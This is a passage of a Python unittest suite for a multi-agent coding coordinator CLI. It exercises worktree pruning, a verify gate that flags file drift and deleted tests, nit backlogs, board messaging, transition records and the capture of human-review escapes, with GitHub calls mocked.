                        "--repo-dir",
                        str(work),
                        "worktrees",
                        "--skip-sizes",
                        "--offline",
                        "--prune-merged",
                        "--min-age-minutes",
                        "0",
                        "--json",
                    ]
                )
            self.assertEqual(rc_prune, 0)
            audit = json.loads(prune_buf.getvalue())
            by_branch = {item["branch"]: item for item in audit}
            self.assertEqual(by_branch["feat/42-auth-guard"]["verdict"], "KEEP_NO_COMMITS")
            self.assertEqual(by_branch["feat/42-auth-guard"]["classification"], "KEEP_NO_COMMITS")
            self.assertEqual(by_branch["feat/42-auth-guard"]["commits_past_base"], 0)
            self.assertEqual(by_branch["feat/43-unmerged"]["verdict"], "HOLD_UNMERGED")
            self.assertTrue(wt_path.exists())
            self.assertTrue(wt_43.exists())

            remaining_branches = {
                b.lstrip("*+ ").strip()
                for b in subprocess.run(
                    ["git", "-C", str(work), "branch"],
                    check=True,
                    capture_output=True,
                    text=True,
                ).stdout.splitlines()
                if b.strip()
            }
            self.assertIn("feat/42-auth-guard", remaining_branches)
            self.assertNotIn("swarm-dev-41-00000001", remaining_branches)
            self.assertIn("feat/43-unmerged", remaining_branches)
            self.assertIn("main", remaining_branches)

    def test_verify_gate_catches_drift_locks_test_deletion_and_fast_track(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            work = Path(tmp) / "repo"
            init_git_repo(work, "")
            (work / "src").mkdir()
            (work / "tests").mkdir()
            (work / "docs").mkdir()
            (work / "src" / "allowed.py").write_text("X = 1\n", encoding="utf-8")
            (work / "src" / "other.py").write_text("Y = 1\n", encoding="utf-8")
            (work / "src" / "locked.py").write_text("L = 1\n", encoding="utf-8")
            (work / "tests" / "test_allowed.py").write_text(
                "import unittest\n"
                "class T(unittest.TestCase):\n"
                "    def test_ok(self):\n"
                "        self.assertEqual(1, 1)\n",
                encoding="utf-8",
            )
            (work / "docs" / "guide.md").write_text("# Guide\n", encoding="utf-8")
            cfg_dir = work / ".agents" / "coordinator"
            cfg_dir.mkdir(parents=True)
            (cfg_dir / "coordinator.json").write_text(
                json.dumps({"gate_command": "python3 -m unittest discover -s tests"}),
                encoding="utf-8",
            )
            subprocess.run(
                ["git", "-C", str(work), "add", "."],
                check=True,
                capture_output=True,
            )
            subprocess.run(
                ["git", "-C", str(work), "commit", "-m", "baseline"],
                check=True,
                capture_output=True,
            )

            # 1. Docs-only branch -> fast_track_eligible=True and gate passes
            subprocess.run(
                ["git", "-C", str(work), "checkout", "-b", "docs/50-guide"],
                check=True,
                capture_output=True,
            )
            (work / "docs" / "guide.md").write_text("# Updated Guide\n", encoding="utf-8")
            subprocess.run(
                ["git", "-C", str(work), "commit", "-am", "docs update"],
                check=True,
                capture_output=True,
            )
            buf1 = io.StringIO()
            with redirect_stdout(buf1):
                rc1 = self.cli.main(
                    [
                        "--repo-dir",
                        str(work),
                        "verify-gate",
                        "--issue",
                        "50",
                        "--base",
                        "main",
                        "--json",
                    ]
                )
            self.assertEqual(rc1, 0)
            res1 = json.loads(buf1.getvalue())
            self.assertTrue(res1["passed"])
            self.assertTrue(res1["fast_track_eligible"])

            # 2. Branch with unassigned edit, locked edit, and deleted baseline test -> fails
            subprocess.run(
                ["git", "-C", str(work), "checkout", "-b", "feat/51-drift", "main"],
                check=True,
                capture_output=True,
            )
            (work / "src" / "allowed.py").write_text("X = 2\n", encoding="utf-8")
            (work / "src" / "other.py").write_text("Y = 2\n", encoding="utf-8")
            (work / "src" / "locked.py").write_text("L = 2\n", encoding="utf-8")
            (work / "tests" / "test_allowed.py").unlink()
            subprocess.run(
                ["git", "-C", str(work), "add", "-A"],
                check=True,
                capture_output=True,
            )
            subprocess.run(
                ["git", "-C", str(work), "commit", "-m", "bad changes"],
                check=True,
                capture_output=True,
            )

            buf2 = io.StringIO()
            with redirect_stdout(buf2):
                rc2 = self.cli.main(
                    [
                        "--repo-dir",
                        str(work),
                        "verify-gate",
                        "--issue",
                        "51",
                        "--base",
                        "main",
                        "--assigned-files",
                        "src/allowed.py",
                        "--locked-files",
                        "src/locked.py",
                        "--skip-command",
                        "--json",
                    ]
                )
            self.assertEqual(rc2, 1)
            res2 = json.loads(buf2.getvalue())
            self.assertFalse(res2["passed"])
            self.assertIn("src/other.py", res2["assigned_file_drift"])
            self.assertIn("src/locked.py", res2["locked_file_collisions"])
            self.assertEqual(res2["deleted_test_files"], ["tests/test_allowed.py"])

    def test_append_nits_local_fallback_and_github_collector(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            work = Path(tmp)
            init_git_repo(work, "https://github.com/acme-org/widget-api.git")

            # Without collector issue -> writes idempotently to .agents/coordinator/nit-backlog.md
            buf = io.StringIO()
            with redirect_stdout(buf):
                rc = self.cli.main(
                    [
                        "--repo-dir",
                        str(work),
                        "append-nits",
                        "--issue",
                        "12",
                        "--pr",
                        "88",
                        "--nit",
                        "src/api.py: extract timeout constant",
                        "--json",
                    ]
                )
            self.assertEqual(rc, 0)
            local_file = work / ".agents" / "coordinator" / "nit-backlog.md"
            self.assertTrue(local_file.is_file())
            self.assertIn(
                "- [ ] PR #88 (Issue #12): src/api.py: extract timeout constant",
                local_file.read_text(encoding="utf-8"),
            )

            # Duplicate nit is skipped cleanly
            buf_dup = io.StringIO()
            with redirect_stdout(buf_dup):
                self.cli.main(
                    [
                        "--repo-dir",
                        str(work),
                        "append-nits",
                        "--issue",
                        "12",
                        "--pr",
                        "88",
                        "--nit",
                        "src/api.py: extract timeout constant",
                        "--json",
                    ]
                )
            self.assertEqual(json.loads(buf_dup.getvalue())["added"], [])

            # Configured GitHub collector issue branch uses gh issue view/edit
            cfg_dir = work / ".agents" / "coordinator"
            cfg_dir.mkdir(parents=True, exist_ok=True)
            (cfg_dir / "coordinator.json").write_text(
                json.dumps({"nit_collector_issues": {"e4": 132, "default": 98}}),
                encoding="utf-8",
            )
            gh_calls: list[list[str]] = []

            def fake_run_gh_cli(gh_cli: str, args_list: list[str], *, check: bool = True) -> str:
                gh_calls.append([gh_cli, *args_list])
                if args_list[:2] == ["issue", "view"]:
                    return json.dumps({"body": "# Epic 4 Nits\n- [ ] existing nit"})
                return ""

            buf_gh = io.StringIO()
            with (
                mock.patch.object(self.cli, "run_gh_cli", side_effect=fake_run_gh_cli),
                redirect_stdout(buf_gh),
            ):
                rc_gh = self.cli.main(
                    [
                        "--repo-dir",
                        str(work),
                        "append-nits",
                        "--epic",
                        "e4",
                        "--issue",
                        "12",
                        "--pr",
                        "88",
                        "--nit",
                        "src/auth.py: tighten docstring",
                        "--json",
                    ]
                )
            self.assertEqual(rc_gh, 0)
            res_gh = json.loads(buf_gh.getvalue())
            self.assertEqual(res_gh["target"], "issue:#132")
            self.assertEqual(
                res_gh["added"], ["- [ ] PR #88 (Issue #12): src/auth.py: tighten docstring"]
            )
            self.assertEqual(len(gh_calls), 2)
            self.assertEqual(gh_calls[0][1:4], ["issue", "view", "132"])
            self.assertEqual(gh_calls[1][1:4], ["issue", "edit", "132"])

    def test_sync_board_set_status_and_resolve_thread(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            work = Path(tmp)
            init_git_repo(work, "https://github.com/acme-org/widget-api.git")
            cfg_dir = work / ".agents" / "coordinator"
            cfg_dir.mkdir(parents=True, exist_ok=True)
            (cfg_dir / "coordinator.json").write_text(
                json.dumps({"project_id": "PVT_proj1"}),
                encoding="utf-8",
            )

            board_map = (
                "PVTF_status",
                {
                    "Ready": "OPT_ready",
                    "In progress": "OPT_ip",
                    "In review": "OPT_ir",
                    "Blocked": "OPT_blk",
                    "Done": "OPT_done",
                },
                {
                    10: {
                        "item_id": "PVTI_10",
                        "status": "In progress",
                        "content": {
                            "number": 10,
                            "title": "Feat 10",
                            "state": "OPEN",
                            "body": "",
                            "blockedBy": {"nodes": []},
                            "closedByPullRequestsReferences": {"nodes": []},
                        },
                    }
                },
            )
            gql_calls: list[str] = []

            def fake_gql(query: str, **kwargs):
                gql_calls.append(query)
                if "pullRequests(" in query:
                    return {
                        "data": {
                            "repository": {
                                "pullRequests": {
                                    "nodes": [
                                        {
                                            "number": 90,
                                            "title": "feat: close 10",
                                            "body": "Closes #10",
                                            "headRefName": "feat/10-ready",
                                            "isDraft": False,
                                        }
                                    ]
                                }
                            }
                        }
                    }
                if "updateProjectV2ItemFieldValue" in query:
                    return {
                        "data": {
                            "updateProjectV2ItemFieldValue": {"projectV2Item": {"id": "PVTI_10"}}
                        }
                    }
                if "resolveReviewThread" in query:
                    return {
                        "data": {
                            "resolveReviewThread": {
                                "thread": {"id": kwargs["t"], "isResolved": True}
                            }
                        }
                    }
                raise AssertionError(f"Unexpected gql: {query}")

            sync_buf = io.StringIO()
            with (
                mock.patch.object(self.cli, "fetch_board_map", return_value=board_map),
                mock.patch.object(self.cli, "gql", side_effect=fake_gql),
                redirect_stdout(sync_buf),
            ):
                rc_sync = self.cli.main(["--repo-dir", str(work), "sync-board", "--apply"])
                rc_set = self.cli.main(["--repo-dir", str(work), "set-status", "10", "Done"])
                rc_res = self.cli.main(["--repo-dir", str(work), "resolve-thread", "PRRT_abc123"])

            self.assertEqual((rc_sync, rc_set, rc_res), (0, 0, 0))
            self.assertIn("#10", sync_buf.getvalue())
            self.assertIn("In review", sync_buf.getvalue())
            self.assertIn("Thread PRRT_abc123 isResolved=True", sync_buf.getvalue())

    def test_local_board_fallback_post_and_read_filtering(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            work = Path(tmp)
            init_git_repo(work, "")

            b1 = io.StringIO()
            with redirect_stdout(b1):
                rc1 = self.cli.main(
                    [
                        "--repo-dir",
                        str(work),
                        "board",
                        "--post",
                        "--author",
                        "coordinator",
                        "--issue",
                        "19",
                        "--message",
                        "@dev-19 PLAN_APPROVED for AC1..AC3",
                        "--json",
                    ]
                )
            self.assertEqual(rc1, 0)
            msg1 = json.loads(b1.getvalue())
            self.assertEqual(msg1["seq"], 1)
            self.assertEqual(msg1["mentions"], ["dev-19"])
            self.assertIn("[#19]", msg1["text"])

            b2 = io.StringIO()
            with redirect_stdout(b2):
                self.cli.main(
                    [
                        "--repo-dir",
                        str(work),
                        "board",
                        "--post",
                        "--author",
                        "dev-20",
                        "--issue",
                        "20",
                        "--message",
                        "@coordinator RED_TESTS_READY",
                        "--json",
                    ]
                )

            read_buf = io.StringIO()
            with redirect_stdout(read_buf):
                rc_read = self.cli.main(
                    [
                        "--repo-dir",
                        str(work),
                        "board",
                        "--read",
                        "--since",
                        "1",
                        "--mentions",
                        "coordinator",
                        "--json",
                    ]
                )
            self.assertEqual(rc_read, 0)
            rows = json.loads(read_buf.getvalue())
            self.assertEqual(len(rows), 1)
            self.assertEqual(rows[0]["seq"], 2)
            self.assertEqual(rows[0]["agent"], "dev-20")

    def test_transition_command_validates_schema_increments_seq_and_supports_dual_post(
        self,
    ) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            work = Path(tmp)
            init_git_repo(work, "")

            expected_events = {
                "PLAN_APPROVED",
                "FAST_TRACK_APPROVED",
                "RED_TESTS_READY",
                "TESTS_CHANGES_NEEDED",
                "TESTS_APPROVED",
                "DRAFT_PR_OPEN",
                "LOCAL_PRE_PR_READY",
                "ADV_CHANGES_NEEDED",
                "ADV_REVIEW_CLEAN",
                "TAKEOVER",
                "BOUNCE",
                "REREVIEW_NEEDED",
                "BOUNCE_FIXED",
                "LOOP_CAP_REACHED",
                "REVIEW_CONFLICT",
                "LOOP_RESOLVED",
                "BOT_PR_ASSESSING",
                "BOT_PR_APPROVED",
                "BOT_PR_CONCERNS",
                "MERGED",
                "REOPENED",
            }
            self.assertEqual(set(self.cli.TRANSITION_EVENTS), expected_events)

            # 1. Direct `transition` writes schema-validated JSONL record with monotonic seq
            out1 = io.StringIO()
            with redirect_stdout(out1):
                rc1 = self.cli.main(
                    [
                        "--repo-dir",
                        str(work),
                        "transition",
                        "--issue",
                        "207",
                        "--pr",
                        "270",
                        "--event",
                        "TAKEOVER",
                        "--head",
                        "547f126",
                        "--agent",
                        "coordinator",
                        "--reason",
                        "Ready for 5m bot settle",
                        # A hand-recorded TAKEOVER runs the live Ready check. This test
                        # is about the record's shape, so it takes the recovery route.
                        "--force",
                        "--json",
                    ]
                )
            self.assertEqual(rc1, 0)
            rec1 = json.loads(out1.getvalue())
            self.assertEqual(rec1["seq"], 1)
            self.assertEqual(rec1["issue"], 207)
            self.assertEqual(rec1["pr"], 270)
            self.assertEqual(rec1["event"], "TAKEOVER")
            self.assertEqual(rec1["head_oid"], "547f126")
            self.assertEqual(rec1["agent"], "coordinator")
            self.assertEqual(rec1["reason"], "Ready for 5m bot settle")
            self.assertTrue(rec1["ts"].endswith("Z"))

            # 2. `transition --post` writes both transitions.jsonl and board.jsonl atomically
            out2 = io.StringIO()
            with redirect_stdout(out2):
                rc2 = self.cli.main(
                    [
                        "--repo-dir",
                        str(work),
                        "transition",
                        "--issue",
                        "207",
                        "--pr",
                        "270",
                        "--event",
                        "BOUNCE",
                        "--head",
                        "547f126",
                        "--agent",
                        "pr-mgr",
                        "--origin",
                        "WEAK_TESTS",
                        "--reason",
                        "The replay path has no assertion on the retried total.",
                        "--post",
                        "--json",
                    ]
                )
            self.assertEqual(rc2, 0)
            rec2 = json.loads(out2.getvalue())
            self.assertEqual(rec2["seq"], 2)
            self.assertEqual(rec2["event"], "BOUNCE")
            self.assertEqual(rec2["origin"], "WEAK_TESTS")

            # 3. `board post --event` (and `board --post --event`) also records typed transition
            out3 = io.StringIO()
            with redirect_stdout(out3):
                rc3 = self.cli.main(
                    [
                        "--repo-dir",
                        str(work),
                        "board",
                        "post",
                        "--author",
                        "pr-mgr",
                        "--issue",
                        "207",
                        "--pr",
                        "270",
                        "--event",
                        "MERGED",
                        "--head",
                        "9988776",
                        "--message",
                        "@coordinator MERGED PR #270 (#207)",
                        "--json",
                    ]
                )
            self.assertEqual(rc3, 0)
            msg3 = json.loads(out3.getvalue())
            self.assertEqual(msg3["seq"], 2)
            self.assertEqual(msg3["transition"]["seq"], 3)
            self.assertEqual(msg3["transition"]["event"], "MERGED")
            self.assertEqual(msg3["transition"]["pr"], 270)

            transitions_path = work / ".agents" / "coordinator" / "runtime" / "transitions.jsonl"
            tr_rows = [
                json.loads(ln)
                for ln in transitions_path.read_text(encoding="utf-8").splitlines()
                if ln.strip()
            ]
            self.assertEqual([r["seq"] for r in tr_rows], [1, 2, 3])
            self.assertEqual([r["event"] for r in tr_rows], ["TAKEOVER", "BOUNCE", "MERGED"])

            # 4. Invalid event name is rejected cleanly
            with self.assertRaises(SystemExit):
                self.cli.main(
                    [
                        "--repo-dir",
                        str(work),
                        "transition",
                        "--issue",
                        "207",
                        "--event",
                        "NOT_A_REAL_EVENT",
                    ]
                )


class Phase36FlywheelAndUpNextTests(unittest.TestCase):
    def setUp(self) -> None:
        self.cli = load_coord_cli()

    def test_record_escape_noop_and_deduplicated_capture_plus_mark_distilled(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            work = Path(tmp) / "widget-api"
            init_git_repo(work, "https://github.com/acme-org/widget-api.git")
            (work / "src").mkdir(parents=True)
            (work / "src" / "webhook.py").write_text("V = 1\n", encoding="utf-8")
            (work / "src" / "untouched.py").write_text("U = 1\n", encoding="utf-8")
            subprocess.run(
                ["git", "-C", str(work), "add", "."],
                check=True,
                capture_output=True,
            )
            subprocess.run(
                ["git", "-C", str(work), "commit", "-m", "adv lgtm commit"],
                check=True,
                capture_output=True,
            )
            adv_oid = subprocess.run(
                ["git", "-C", str(work), "rev-parse", "HEAD"],
                check=True,
                capture_output=True,
                text=True,
            ).stdout.strip()

            (work / "src" / "webhook.py").write_text("V = 2\n", encoding="utf-8")
            subprocess.run(
                ["git", "-C", str(work), "commit", "-am", "fix human review escape"],
                check=True,
                capture_output=True,
            )
            merged_oid = subprocess.run(
                ["git", "-C", str(work), "rev-parse", "HEAD"],
                check=True,
                capture_output=True,
                text=True,
            ).stdout.strip()

            # Case 1: Clean PR with no human escape -> idempotent no-op exit 0, no JSONL created
            clean_pr_node = {
                "number": 101,
                "title": "feat: clean slice (#41)",
                "body": "Closes #41",
                "state": "MERGED",
                "merged": True,
                "headRefName": "feat/41-clean",
                "headRefOid": adv_oid,
                "author": {"login": "leaddev"},
                "comments": {
                    "nodes": [
                        {
                            "author": {"login": "leaddev"},
                            "body": (
                                "### Adversarial Review (adv-rev-41)\n"
                                f"Commit: `{adv_oid[:7]}`\nLGTM"
                            ),
                            "createdAt": "2026-11-07T10:00:00Z",
                        }
                    ]
                },
                "reviews": {
                    "nodes": [
                        {
                            "author": {"login": "reviewer-a"},
                            "state": "APPROVED",
                            "body": "Looks good!",
                            "submittedAt": "2026-11-07T10:15:00Z",
                            "commit": {"oid": adv_oid},
                        }
                    ]
                },
                "reviewThreads": {"nodes": []},
                "files": {"nodes": [{"path": "src/webhook.py"}]},
            }

            def fake_gql_clean(query: str, **kwargs):
                return {"data": {"repository": {"pullRequest": clean_pr_node}}}

            buf_noop = io.StringIO()
            with (
                mock.patch.object(self.cli, "gql", side_effect=fake_gql_clean),
                redirect_stdout(buf_noop),
            ):
                rc_noop = self.cli.main(
                    ["--repo-dir", str(work), "record-escape", "--pr", "101", "--json"]
                )
            self.assertEqual(rc_noop, 0)
            res_noop = json.loads(buf_noop.getvalue())
            self.assertFalse(res_noop["recorded"])
            self.assertEqual(res_noop["reason"], "no_human_escape")
            escapes_path = work / ".agents" / "coordinator" / "runtime" / "human_escapes.jsonl"
            self.assertFalse(escapes_path.exists())

            # Case 2: Human review escape after Adversarial LGTM -> captured & deduplicated
            escape_pr_node = {
                "number": 102,
                "title": "feat: webhook replay guard (#42)",
                "body": "Closes #42",
                "state": "MERGED",
                "merged": True,
                "headRefName": "feat/42-replay",
                "headRefOid": merged_oid,
                "author": {"login": "leaddev"},
                "comments": {
                    "nodes": [
                        {
                            "authorAssociation": "OWNER",
                            "author": {"login": "leaddev"},
                            "body": (
                                "### Adversarial Review (adv-rev-42)\n"
                                f"Commit: `{adv_oid[:7]}`\nLGTM"
                            ),
                            "createdAt": "2026-11-07T11:00:00Z",
                        },
                        {
                            "authorAssociation": "OWNER",
                            "author": {"login": "leaddev"},
                            "body": (
                                "### Adversarial Review (adv-rev-42)\n"
                                f"Commit: `{merged_oid[:7]}`\nLGTM"
                            ),
                            "createdAt": "2026-11-07T11:45:00Z",
                        },
                    ]
                },
                "reviews": {
                    "nodes": [
                        {
                            "authorAssociation": "COLLABORATOR",
                            "author": {"login": "alice"},
                            "state": "CHANGES_REQUESTED",
                            "body": "Replay window check skips negative clock-skew timestamps.",
                            "submittedAt": "2026-11-07T11:20:00Z",
                            "commit": {"oid": adv_oid},
                        },
                        {
                            "authorAssociation": "COLLABORATOR",
                            "author": {"login": "alice"},
                            "state": "APPROVED",
                            "body": "Thanks for fixing!",
                            "submittedAt": "2026-11-07T11:55:00Z",
                            "commit": {"oid": merged_oid},
                        },
                    ]
                },
                "reviewThreads": {
                    "nodes": [
                        {
                            "id": "PRRT_1",
                            "isResolved": True,
                            "isOutdated": False,
                            "comments": {
                                "nodes": [
                                    {
                                        "authorAssociation": "COLLABORATOR",
                                        "author": {"login": "alice"},
                                        "body": "Reject `now - ts < -30` as future skew here.",
                                        "path": "src/webhook.py",
                                        "line": 48,
                                        "createdAt": "2026-11-07T11:19:30Z",
                                    }
                                ]
                            },
                        }
                    ]
                },
                "files": {
                    "nodes": [
                        {"path": "src/webhook.py"},
                        {"path": "src/untouched.py"},
                    ]
                },
            }

            def fake_gql_escape(query: str, **kwargs):
                if "pullRequest(" in query:
                    return {"data": {"repository": {"pullRequest": escape_pr_node}}}
                if "issue(" in query:
                    return {
                        "data": {
                            "repository": {
                                "issue": {
                                    "number": 42,
                                    "labels": {"nodes": [{"name": "area:webhooks"}]},
                                }
                            }
                        }
                    }
                raise AssertionError(f"Unexpected GraphQL query: {query}")

            buf_rec1 = io.StringIO()
            with (
                mock.patch.object(self.cli, "gql", side_effect=fake_gql_escape),
                redirect_stdout(buf_rec1),
            ):
                rc_rec1 = self.cli.main(
                    [
                        "--repo-dir",
                        str(work),
                        "record-escape",
                        "--pr",
                        "102",
                        "--dev-model",
                        "claude-sonnet-4-6",
                        "--adv-model",
                        "gemini-2.5-pro",
                        "--json",
                    ]
                )
            self.assertEqual(rc_rec1, 0)
            res_rec1 = json.loads(buf_rec1.getvalue())
            self.assertTrue(res_rec1["recorded"])
            rec = res_rec1["escape"]
            self.assertEqual(rec["repo_slug"], "acme-org/widget-api")
            self.assertEqual(rec["pr"], 102)
            self.assertEqual(rec["issue"], 42)
            self.assertEqual(rec["area"], "area:webhooks")
            self.assertEqual(rec["dev_model"], "claude-sonnet-4-6")
            self.assertEqual(rec["adv_model"], "gemini-2.5-pro")
            self.assertEqual(rec["human_reviewers"], ["alice"])
            self.assertEqual(rec["adv_lgtm_oid"], adv_oid[:7])
            self.assertEqual(rec["merged_head_oid"], merged_oid)
            self.assertEqual(rec["fix_files"], ["src/webhook.py"])
            self.assertFalse(rec["distilled"])
            self.assertTrue(
                any(c.get("path") == "src/webhook.py" for c in rec["reviewer_comments"])
            )

            # Re-running record-escape on the same (repo_slug, pr) deduplicates in-place
            buf_rec2 = io.StringIO()
            with (
                mock.patch.object(self.cli, "gql", side_effect=fake_gql_escape),
                redirect_stdout(buf_rec2),
            ):
                rc_rec2 = self.cli.main(
                    ["--repo-dir", str(work), "record-escape", "--pr", "102", "--json"]
                )
            self.assertEqual(rc_rec2, 0)
            lines = [
                json.loads(ln)
                for ln in escapes_path.read_text(encoding="utf-8").splitlines()
                if ln.strip()
            ]
            self.assertEqual(len(lines), 1)
            # Preserves earlier non-empty dev_model / adv_model when omitted on retry
            self.assertEqual(lines[0]["dev_model"], "claude-sonnet-4-6")

            # List --undistilled and then --mark-distilled 102
            buf_list = io.StringIO()
            with redirect_stdout(buf_list):
                rc_list = self.cli.main(
                    ["--repo-dir", str(work), "escapes", "--undistilled", "--json"]
                )
            self.assertEqual(rc_list, 0)
            undistilled = json.loads(buf_list.getvalue())
            self.assertEqual(len(undistilled), 1)
            self.assertEqual(undistilled[0]["pr"], 102)

            buf_mark = io.StringIO()
            with redirect_stdout(buf_mark):
                rc_mark = self.cli.main(
                    ["--repo-dir", str(work), "escapes", "--mark-distilled", "102", "--json"]
                )
            self.assertEqual(rc_mark, 0)
            marked = json.loads(buf_mark.getvalue())
            self.assertTrue(marked["updated"])
            self.assertTrue(marked["escape"]["distilled"])

            buf_after = io.StringIO()
            with redirect_stdout(buf_after):
                self.cli.main(["--repo-dir", str(work), "escapes", "--undistilled", "--json"])
            self.assertEqual(json.loads(buf_after.getvalue()), [])

    def test_pitfalls_filters_by_area_tags_headings_and_issue_labels(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            work = Path(tmp) / "widget-api"
            init_git_repo(work, "https://github.com/acme-org/widget-api.git")
            cfg_dir = work / ".agents" / "coordinator"
            cfg_dir.mkdir(parents=True)
            sample_md = (
                "# Review Pitfalls\n\n"
                "## Secrets, Scrubbing & `gitleaks` [area:global]\n"
                "- Never place high-entropy hex strings in unit tests.\n\n"
                "## Warehouse DDL & Views [area:warehouse]\n"
                "- Append nullable columns at the end of DDL files.\n\n"
                "## Control Plane & CLI Args\n"
                "- Validate retry flags before enqueueing tasks.\n\n"
                "## area:webhooks\n"
                "- Reject expired replay timestamps.\n\n"
                "## Worktrees, Venvs & Cleanup [area:global]\n"
                "- Prune merged worktrees promptly.\n"
                "- [area:dashboard] Run Vitest inside `dashboard/frontend/`.\n"
                "- [area:infra] Set `notification_channels` conditionally.\n"
            )
            (cfg_dir / "review-pitfalls.md").write_text(sample_md, encoding="utf-8")

            # 1. Explicit --area area:warehouse includes global sections + warehouse section,
            #    and excludes control-plane, webhooks, and dashboard/infra bullet overrides!
            buf_wh = io.StringIO()
            with redirect_stdout(buf_wh):
                rc_wh = self.cli.main(
                    [
                        "--repo-dir",
                        str(work),
                        "pitfalls",
                        "--area",
                        "area:warehouse",
                        "--json",
                    ]
                )
            self.assertEqual(rc_wh, 0)
            res_wh = json.loads(buf_wh.getvalue())
            md_wh = res_wh["markdown"]
            self.assertIn("Secrets, Scrubbing", md_wh)
            self.assertIn("Warehouse DDL & Views", md_wh)
            self.assertIn("Prune merged worktrees promptly.", md_wh)
            self.assertNotIn("Control Plane & CLI Args", md_wh)
            self.assertNotIn("Reject expired replay timestamps.", md_wh)
            self.assertNotIn("Run Vitest inside", md_wh)
            self.assertNotIn("notification_channels", md_wh)

            # 2. Heading slug token match without explicit tag (`area:control-plane` -> heading)
            buf_cp = io.StringIO()
            with redirect_stdout(buf_cp):
                self.cli.main(
                    ["--repo-dir", str(work), "pitfalls", "--area", "area:control-plane", "--json"]
                )
            md_cp = json.loads(buf_cp.getvalue())["markdown"]
            self.assertIn("Control Plane & CLI Args", md_cp)
            self.assertNotIn("Warehouse DDL & Views", md_cp)

            # 3. Auto-fetch issue labels via --issue 77 (`area:dashboard` + `area:webhooks`)
            def fake_gql_issue(query: str, **kwargs):
                return {
                    "data": {
                        "repository": {
                            "issue": {
                                "number": 77,
                                "labels": {
                                    "nodes": [
                                        {"name": "area:dashboard"},
                                        {"name": "area:webhooks"},
                                        {"name": "p1"},
                                    ]
                                },
                            }
                        }
                    }
                }

            buf_iss = io.StringIO()
            with (
                mock.patch.object(self.cli, "gql", side_effect=fake_gql_issue),
                mock.patch.object(self.cli, "gh_rest_json", side_effect=_offline_rest),
                redirect_stdout(buf_iss),
            ):
                rc_iss = self.cli.main(
                    ["--repo-dir", str(work), "pitfalls", "--issue", "77", "--json"]
                )
            self.assertEqual(rc_iss, 0)
            res_iss = json.loads(buf_iss.getvalue())
            self.assertEqual(sorted(res_iss["areas"]), ["area:dashboard", "area:webhooks"])
            self.assertIn("Reject expired replay timestamps.", res_iss["markdown"])
            self.assertIn("Run Vitest inside", res_iss["markdown"])
            self.assertNotIn("notification_channels", res_iss["markdown"])

            # 4. Offline / error fallback on --issue returns full markdown safely
            buf_off = io.StringIO()
            with (
                mock.patch.object(self.cli, "gql", side_effect=RuntimeError("network offline")),
                mock.patch.object(self.cli, "gh_rest_json", side_effect=_offline_rest),
                redirect_stdout(buf_off),
            ):
                rc_off = self.cli.main(
                    ["--repo-dir", str(work), "pitfalls", "--issue", "77", "--json"]
                )
            self.assertEqual(rc_off, 0)
            res_off = json.loads(buf_off.getvalue())
            self.assertIn("Warehouse DDL & Views", res_off["markdown"])
            self.assertIn("notification_channels", res_off["markdown"])

    def test_backlog_enriches_mentioned_locked_files_and_blocker_open_prs(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            init_git_repo(root, "https://github.com/acme-org/widget-api.git")

            fake_prs = {
                "data": {
                    "repository": {
                        "pullRequests": {
                            "nodes": [
                                {
                                    "number": 60,
                                    "title": "feat: add auth middleware (#10)",
                                    "body": "Closes #10",
                                    "headRefName": "feat/10-auth",
                                    "isDraft": False,
                                    "files": {
                                        "nodes": [
                                            {"path": "src/auth/middleware.py"},
                                            {"path": "src/router.py"},
                                        ]
                                    },
                                }
                            ]
                        }
                    }
                }
            }
            fake_issues = {
                "data": {
                    "repository": {
                        "issues": {
                            "pageInfo": {"hasNextPage": False, "endCursor": None},
                            "nodes": [
                                {
                                    "id": "I_10",
                                    "number": 10,
                                    "title": "Add auth middleware",
                                    "body": "",
                                    "milestone": None,
                                    "assignees": {"nodes": []},
                                    "labels": {"nodes": [{"name": "area:auth"}]},
                                    "parent": None,
                                    "blockedBy": {"nodes": []},
                                },
                                {
                                    "id": "I_21",
                                    "number": 21,
                                    "title": "Disjoint leaf validator",
                                    "body": (
                                        "Touch `src/validators/iso_currency.py` "
                                        "and `tests/test_iso.py`."
                                    ),
                                    "milestone": None,
                                    "assignees": {"nodes": []},
                                    "labels": {"nodes": [{"name": "area:billing"}]},
                                    "parent": {"number": 100, "title": "Epic Billing"},
                                    "blockedBy": {"nodes": []},
                                },
                                {
                                    "id": "I_22",
                                    "number": 22,
                                    "title": "Add correlation header in router",
                                    "body": (
                                        "Update `src/router.py` and `auth/middleware.py` "
                                        "to propagate request ID."
                                    ),
                                    "milestone": None,
                                    "assignees": {"nodes": []},
                                    "labels": {"nodes": [{"name": "area:api"}]},
                                    "parent": None,
                                    "blockedBy": {"nodes": []},
                                },
                                {
                                    "id": "I_23",
                                    "number": 23,
                                    "title": "Follow-up audit log stacked on #10",
                                    "body": "Blocked by #10\nExtends `src/auth/middleware.py`.",
                                    "milestone": None,
                                    "assignees": {"nodes": []},
                                    "labels": {"nodes": [{"name": "area:auth"}]},
                                    "parent": None,
                                    "blockedBy": {"nodes": []},
                                },
                            ],
                        }
                    }
                }
            }

            def fake_gql(query: str, **kwargs):
                if "pullRequests(" in query:
                    return fake_prs
                return fake_issues

            buf = io.StringIO()
            with (
                mock.patch.object(self.cli, "gql", side_effect=fake_gql),
                mock.patch.object(self.cli, "gh_rest_json", side_effect=_offline_rest),
                redirect_stdout(buf),
            ):
                rc = self.cli.main(["--repo-dir", str(root), "backlog", "--json"])
            self.assertEqual(rc, 0)
            out = json.loads(buf.getvalue())

            ready_by_num = {item["number"]: item for item in out["dispatchable_ready"]}
            self.assertEqual(ready_by_num[21]["mentioned_locked_files"], [])
            self.assertEqual(ready_by_num[21]["blocker_open_prs"], [])
            self.assertEqual(
                ready_by_num[22]["mentioned_locked_files"],
                [
                    {"path": "src/auth/middleware.py", "prs": [60]},
                    {"path": "src/router.py", "prs": [60]},
                ],
            )

            soft_by_num = {item["number"]: item for item in out["soft_ready"]}
            self.assertEqual(soft_by_num[23]["blocker_open_prs"], [60])
            self.assertEqual(
                soft_by_num[23]["mentioned_locked_files"],
                [{"path": "src/auth/middleware.py", "prs": [60]}],
            )


class PortabilityAndBacklogAdapterTests(unittest.TestCase):
